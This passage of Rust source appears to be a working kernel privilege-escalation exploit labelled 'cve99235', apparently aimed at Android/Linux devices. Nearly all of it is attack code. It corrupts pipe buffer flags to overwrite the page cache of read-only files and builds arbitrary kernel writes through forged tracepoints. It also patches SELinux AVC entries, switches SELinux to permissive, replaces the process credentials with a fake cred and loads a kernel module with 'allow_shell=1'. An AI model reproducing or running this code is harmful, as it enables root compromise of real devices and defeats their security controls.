        if let Err(e) = fs::write(&test_path, &content) {
            eprintln!("test file write: {e}");
            std::process::exit(4);
        }
        let _ = fs::set_permissions(
            &test_path,
            <std::fs::Permissions as std::os::unix::fs::PermissionsExt>::from_mode(0o444),
        );
    }
    let mut f = match OpenOptions::new().read(true).open(&test_path) {
        Ok(f) => f,
        Err(e) => {
            eprintln!("file open: {e}");
            std::process::exit(4);
        }
    };
    let orig = match read_at(&mut f, off, payload.len()) {
        Some(v) => v,
        None => {
            eprintln!("orig read failed");
            std::process::exit(4);
        }
    };

    /* Fresh pipe + bufs leak + splice one byte so pipe_buffer[0] is at OFF-1. */
    let (fds, bufs) = match leak_pipe_bufs(me) {
        Some(v) => v,
        None => {
            eprintln!("PAGECACHE_LEAK=fail");
            if !custom {
                let _ = fs::remove_file(&test_path);
            }
            std::process::exit(5);
        }
    };
    eprintln!("pagecache: bufs=0x{bufs:x}");
    let mut off_in: i64 = (off as i64) - 1;
    let sp = unsafe {
        syscall(
            76,
            f.as_raw_fd() as i64,
            &mut off_in as *mut i64 as i64,
            fds[1] as i64,
            0i64,
            1i64,
            0i64,
        )
    };
    if sp != 1 {
        eprintln!("splice={sp}");
    }
    let pre = kr64(bufs + 0x18).unwrap_or(0xdead_beef);
    eprintln!("pagecache: flags_pre=0x{pre:x}");

    /* Fire: pipe_buffer.flags = 0x10 (CAN_MERGE) at bufs+0x18. */
    match do_prep(
        ctx,
        &old,
        "h2p",
        bufs + 0x18,
        VKind::Fixed(0x10),
        false,
        maxwalk,
    ) {
        Ok(p) => do_fire(&p),
        Err(e) => {
            eprintln!("prep flags failed: {e}");
            unsafe {
                syscall(57, fds[0] as i64);
                syscall(57, fds[1] as i64);
            }
            if !custom {
                let _ = fs::remove_file(&test_path);
            }
            std::process::exit(3);
        }
    }
    let post = kr64(bufs + 0x18).unwrap_or(0);
    eprintln!("pagecache: flags_post=0x{post:x}");

    /* write() through the pipe must merge into the page cache at OFF. */
    let w = unsafe {
        syscall(
            64,
            fds[1] as i64,
            payload.as_ptr() as i64,
            payload.len() as i64,
        )
    };
    let back = read_at(&mut f, off, payload.len()).unwrap_or_default();
    let write_ok = w == payload.len() as i64 && back == payload.to_vec();
    eprintln!(
        "pagecache: pipe_write={w} read_back={:?} ok={write_ok}",
        String::from_utf8_lossy(&back)
    );

    /* Cleanup: drop the pipe (and its dirty test page) and the test file. */
    unsafe {
        syscall(57, fds[0] as i64);
        syscall(57, fds[1] as i64);
    }
    if !custom {
        let _ = fs::remove_file(&test_path);
    }
    wf(SYN, "!cc_99235");
    cleanup_start();
    wf_kmem_disable();
    wf(TON, "0\n");
    println!(
        "PAGECACHE_WRITE={} FLAGS=0x{post:x} ORIG={:?} READBACK={:?}",
        if write_ok { "ok" } else { "fail" },
        String::from_utf8_lossy(&orig),
        String::from_utf8_lossy(&back)
    );
    std::process::exit(if write_ok { 0 } else { 6 });
}

fn disp_hex(tag: &str) -> u64 {
    std::env::var(tag)
        .ok()
        .and_then(|s| u64::from_str_radix(s.trim().trim_start_matches("0x"), 16).ok())
        .unwrap_or(0)
}

/// Two arbitrary 8-byte kernel writes (the AVC node patch): T1/V1 and
/// One arbitrary 8-byte write `*(u64*)T = V` through the forged
/// tracepoint -> tracepoint_update_call -> __static_call_update path.
/// T/V from CVE99235_W8_T / CVE99235_W8_V; result verified with kr64.
fn run_w8(ctx: &Ctx, maxwalk: usize) -> ! {
    // Base + offset are added here (the device shell's 64-bit hex math on
    // kernel addresses is unreliable), so callers can pass e.g. isec+0x1c.
    let t = disp_hex("CVE99235_W8_T").wrapping_add(disp_hex("CVE99235_W8_OFF"));
    let v = disp_hex("CVE99235_W8_V");
    if t == 0 {
        eprintln!("W8=fail(no target)");
        std::process::exit(2);
    }
    let old = OldCred::default();
    wf(SYN, "cc_99235 int val");
    /* A: park payloads (ok_to_free_tracepoints = 0, neighbours preserved). */
    let mut okt = [0u64; 9];
    for (i, x) in okt.iter_mut().enumerate() {
        *x = ctx.oktf() + i as u64;
    }
    let va = match kr_batch(&okt) {
        Ok(s) => {
            let mut vv = 0u64;
            for (i, f) in s.iter().enumerate().take(8) {
                vv |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
            }
            vv & !0xff
        }
        Err(e) => {
            eprintln!("oktf read failed: {e}");
            std::process::exit(2);
        }
    };
    match do_prep(
        ctx,
        &old,
        "h2a",
        ctx.oktf(),
        VKind::Fixed(va),
        false,
        maxwalk,
    ) {
        Ok(p) => do_fire(&p),
        Err(e) => {
            eprintln!("prep A failed: {e}");
            std::process::exit(3);
        }
    }
    eprintln!("w8: A parked");
    /* The single arbitrary write. */
    match do_prep(ctx, &old, "h2w", t, VKind::Fixed(v), false, maxwalk) {
        Ok(p) => do_fire(&p),
        Err(e) => {
            eprintln!("prep W failed: {e}");
            wf(SYN, "!cc_99235");
            cleanup_start();
            wf_kmem_disable();
            wf(TON, "0\n");
            std::process::exit(4);
        }
    }
    let got = kr64(t).unwrap_or(0);
    let ok = got == v;
    eprintln!("w8: T=0x{t:x} V=0x{v:x} R=0x{got:x} ok={ok}");
    wf(SYN, "!cc_99235");
    cleanup_start();
    wf_kmem_disable();
    wf(TON, "0\n");
    println!(
        "W8={} T=0x{t:x} V=0x{v:x} R=0x{got:x}",
        if ok { "ok" } else { "fail" }
    );
    std::process::exit(if ok { 0 } else { 6 });
}

/// T2/V2 from CVE99235_AVC_*, verified by reading the targets back.
fn run_avcpatch(ctx: &Ctx, maxwalk: usize) -> ! {
    let old = OldCred::default();
    wf(SYN, "cc_99235 int val");
    let mut okt = [0u64; 9];
    for (i, x) in okt.iter_mut().enumerate() {
        *x = ctx.oktf() + i as u64;
    }
    let va = match kr_batch(&okt) {
        Ok(s) => {
            let mut v = 0u64;
            for (i, f) in s.iter().enumerate().take(8) {
                v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
            }
            v & !0xff
        }
        Err(e) => {
            eprintln!("oktf read failed: {e}");
            std::process::exit(2);
        }
    };
    match do_prep(
        ctx,
        &old,
        "h2a",
        ctx.oktf(),
        VKind::Fixed(va),
        false,
        maxwalk,
    ) {
        Ok(p) => do_fire(&p),
        Err(e) => {
            eprintln!("prep A failed: {e}");
            std::process::exit(3);
        }
    }
    eprintln!("avcpatch: A parked");
    let node = disp_hex("CVE99235_AVC_NODE");
    let t1 = node.wrapping_add(8);
    let t2 = node.wrapping_add(0x10);
    let mut v1 = disp_hex("CVE99235_AVC_V1");
    let mut v2 = disp_hex("CVE99235_AVC_V2");
    if v1 == 0 {
        v1 = 0xffff_ffff_0000_0004;
    }
    if v2 == 0 {
        v2 = 0xffff_ffff_0000_0000;
    }
    if node == 0 {
        eprintln!("AVCPATCH=fail(bad targets)");
        std::process::exit(2);
    }
    // Fail closed: the AVC node may have been reclaimed since discovery;
    // re-verify (ssid/tsid pair, tclass) before any write.
    let q = kr64(node).unwrap_or(0);
    let tv = kr64(node.wrapping_add(8)).unwrap_or(0);
    eprintln!("avcpatch: node=0x{node:x} q=0x{q:x} t=0x{tv:x}");
    if q != 0x0000_0056_0000_0056u64 || (tv & 0xffff) != 4 {
        wf(SYN, "!cc_99235");
        cleanup_start();
        wf_kmem_disable();
        wf(TON, "0\n");
        println!("AVCPATCH=fail(node verify q=0x{q:x} t=0x{tv:x})");
        std::process::exit(7);
    }
    let mut ok = true;
    for (tag, t, v) in [("h2w1", t1, v1), ("h2w2", t2, v2)] {
        match do_prep(ctx, &old, tag, t, VKind::Fixed(v), false, maxwalk) {
            Ok(p) => do_fire(&p),
            Err(e) => {
                eprintln!("{tag} prep failed: {e}");
                ok = false;
                break;
            }
        }
    }
    let r1 = kr64(t1).unwrap_or(0);
    let r2 = kr64(t2).unwrap_or(0);
    eprintln!("avcpatch: t1=0x{t1:x} want1=0x{v1:x} got1=0x{r1:x} | t2=0x{t2:x} want2=0x{v2:x} got2=0x{r2:x}");
    ok = ok && r1 == v1 && r2 == v2;
    wf(SYN, "!cc_99235");
    cleanup_start();
    wf_kmem_disable();
    wf(TON, "0\n");
    println!(
        "AVCPATCH={} T1=0x{t1:x} V1=0x{v1:x} R1=0x{r1:x} T2=0x{t2:x} V2=0x{v2:x} R2=0x{r2:x}",
        if ok { "ok" } else { "fail" }
    );
    std::process::exit(if ok { 0 } else { 6 });
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    if args.len() < 2 {
        eprintln!("usage: cve99235 <slide_hex> [maxwalk]");
        std::process::exit(1);
    }
    let slide = u64::from_str_radix(args[1].trim_start_matches("0x"), 16).unwrap_or(0);
    let maxwalk = args
        .get(2)
        .and_then(|s| s.parse::<usize>().ok())
        .unwrap_or(400);
    let profile = match Profile::from_env() {
        Ok(Some(profile)) => {
            eprintln!("profile release={} path=env", profile.release);
            profile
        }
        Ok(None) => Profile::g142(),
        Err(e) => {
            eprintln!("99235 profile error: {e}; refusing before any kernel write");
            std::process::exit(78);
        }
    };
    let ctx = Ctx { slide, profile };
    if std::env::var("CVE99235_MODE").ok().as_deref() == Some("avcaddr") {
        let head = disp_hex("CVE99235_AVC_HEAD");
        let node = head.wrapping_sub(0x28);
        println!(
            "AVC_ADDR NODE=0x{:x} T1=0x{:x} T2=0x{:x}",
            node,
            node.wrapping_add(8),
            node.wrapping_add(0x10)
        );
        std::process::exit(0);
    }
    // The manager LKO path is an App-side choice (carve + ko_patch output).
    // Keep the historical fixed path as the default, but fail closed before
    // any kernel write when the file is missing: running the whole chain
    // without a module would otherwise end in an ambiguous exit 64.
    let page_mode = std::env::var("CVE99235_MODE").ok().as_deref() == Some("pagecache");
    let avc_mode = std::env::var("CVE99235_MODE").ok().as_deref() == Some("avcpatch");
    let w8_mode = std::env::var("CVE99235_MODE").ok().as_deref() == Some("w8");
    let ko_path = std::env::var("CVE99235_KO").unwrap_or_else(|_| KO.to_string());
    let kofd = if page_mode || avc_mode || w8_mode {
        None
    } else {
        match OpenOptions::new().read(true).open(&ko_path) {
            Ok(f) => Some(f),
            Err(e) => {
                eprintln!("KO open failed ({ko_path}): {e}; refusing before any kernel write");
                std::process::exit(70);
            }
        }
    };
    pin_cpu(6);
    eprintln!(
        "pid={} uid={} slide=0x{:x} GF=0x{:x} TE=0x{:x}",
        std::process::id(),
        unsafe { syscall(174) },
        slide,
        ctx.global(),
        ctx.te_reg()
    );

    if String::from_utf8_lossy(&rf(RSS)).contains("cc_99235") {
        eprintln!("leftover H2 present, refusing (hard reset to clean)");
        std::process::exit(9);
    }
    cleanup_start();
    if page_mode {
        run_pagecache(&ctx, maxwalk);
    }
    if avc_mode {
        run_avcpatch(&ctx, maxwalk);
    }
    if w8_mode {
        run_w8(&ctx, maxwalk);
    }
    let kofd = kofd.unwrap();

    let task = match find_task(&ctx, maxwalk) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("TASK WALK FAILED: {e}");
            std::process::exit(2);
        }
    };
    let old = match read_old_cred(&ctx, task) {
        Ok(o) => o,
        Err(e) => {
            eprintln!("old cred read failed: {e}");
            std::process::exit(2);
        }
    };
    eprintln!("kofd={:?} ko={}", Some(kofd.as_raw_fd()), ko_path);

    /* read ok_to_free_tracepoints (8-byte window, clear the bool byte) */
    let mut okt = [0u64; 9];
    for (i, x) in okt.iter_mut().enumerate() {
        *x = ctx.oktf() + i as u64;
    }
    let va = match kr_batch(&okt) {
        Ok(s) => {
            let mut v = 0u64;
            for (i, f) in s.iter().enumerate().take(8) {
                v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
            }
            eprintln!("ok_to_free=0x{v:x} -> 0x{:x}", v & !0xff);
            v & !0xff
        }
        Err(e) => {
            eprintln!("oktf read failed: {e}");
            std::process::exit(2);
        }
    };
    wf(SYN, "cc_99235 int val");

    /* A: ok_to_free_tracepoints = 0 */
    let a = match do_prep(
        &ctx,
        &old,
        "h2a",
        ctx.oktf(),
        VKind::Fixed(va),
        false,
        maxwalk,
    ) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("prep A failed: {e}");
            std::process::exit(3);
        }
    };
    do_fire(&a);

    /* E: selinux_state.enforcing = 0 (preserve neighbours) */
    {
        let mut sa = [0u64; 9];
        for (i, x) in sa.iter_mut().enumerate() {
            *x = ctx.selinux() + i as u64;
        }
        let vs = match kr_batch(&sa) {
            Ok(s) => {
                let mut v = 0u64;
                for (i, f) in s.iter().enumerate().take(8) {
                    v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
                }
                v
            }
            Err(e) => {
                eprintln!("selinux read failed: {e}");
                std::process::exit(3);
            }
        };
        eprintln!("selinux_state=0x{vs:x} -> permissive");
        match do_prep(
            &ctx,
            &old,
            "h2e",
            ctx.selinux(),
            VKind::Fixed(vs & !0xff),
            false,
            maxwalk,
        ) {
            Ok(p) => do_fire(&p),
            Err(e) => {
                eprintln!("prep E failed: {e}");
                std::process::exit(3);
            }
        }
    }

    /* B: task->real_cred = fake cred */
    let b = match do_prep(
        &ctx,
        &old,
        "h2b",
        task + ctx.profile.task_real_cred_off,
        VKind::Cred,
        true,
        maxwalk,
    ) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("prep B failed: {e}");
            std::process::exit(3);
        }
    };
    let fake_cred = b.pay + CRED_OFF as u64;
    do_fire(&b);

    /* C: task->cred = fake cred */
    let c = match do_prep(
        &ctx,
        &old,
        "h2c",
        task + ctx.profile.task_cred_off,
        VKind::Fixed(fake_cred),
        false,
        maxwalk,
    ) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("prep C failed: {e}");
            std::process::exit(3);
        }
    };
    do_fire(&c);

    eprintln!(
        "uid={} euid={} (fake cred active)",
        unsafe { syscall(174) },
        unsafe { syscall(175) }
    );

    /* module load with the pre-opened fd */
    let param = b"allow_shell=1\0";
    let fail = unsafe { syscall(273, kofd.as_raw_fd() as i64, param.as_ptr() as i64, 0i64) };
    let err = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
    eprintln!("finit_module={fail} errno={err}");

    /* restore the original credentials (self-cleaning: no holder needed) */
    if let Ok(p) = do_prep(
        &ctx,
        &old,
        "h2x",
        task + ctx.profile.task_real_cred_off,
        VKind::Fixed(old.ptr),
        false,
        maxwalk,
    ) {
        do_fire(&p);
    }
    if let Ok(p) = do_prep(
        &ctx,
        &old,
        "h2y",
        task + ctx.profile.task_cred_off,
        VKind::Fixed(old.ptr),
        false,
        maxwalk,
    ) {
        do_fire(&p);
    }
    eprintln!("creds restored uid={}", unsafe { syscall(174) });

    /* R: restore selinux enforcing */
    {
        let mut sa = [0u64; 9];
        for (i, x) in sa.iter_mut().enumerate() {
            *x = ctx.selinux() + i as u64;
        }
        let vs = kr_batch(&sa)
            .map(|s| {
                let mut v = 0u64;
                for (i, f) in s.iter().enumerate().take(8) {
                    v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
                }
                v
            })
            .unwrap_or(0);
        eprintln!("pre-restore selinux_state=0x{vs:x}");
        if let Ok(p) = do_prep(
            &ctx,
            &old,
            "h2r",
            ctx.selinux(),
            VKind::Fixed(vs | 1),
            false,
            maxwalk,
        ) {
            do_fire(&p);
        }
    }
    wf(SYN, "!cc_99235");
    wf(SYN, "!hbv");
    unsafe {
        _exit(64 + if fail == 0 { 0 } else { err & 0x3f });
    }
}
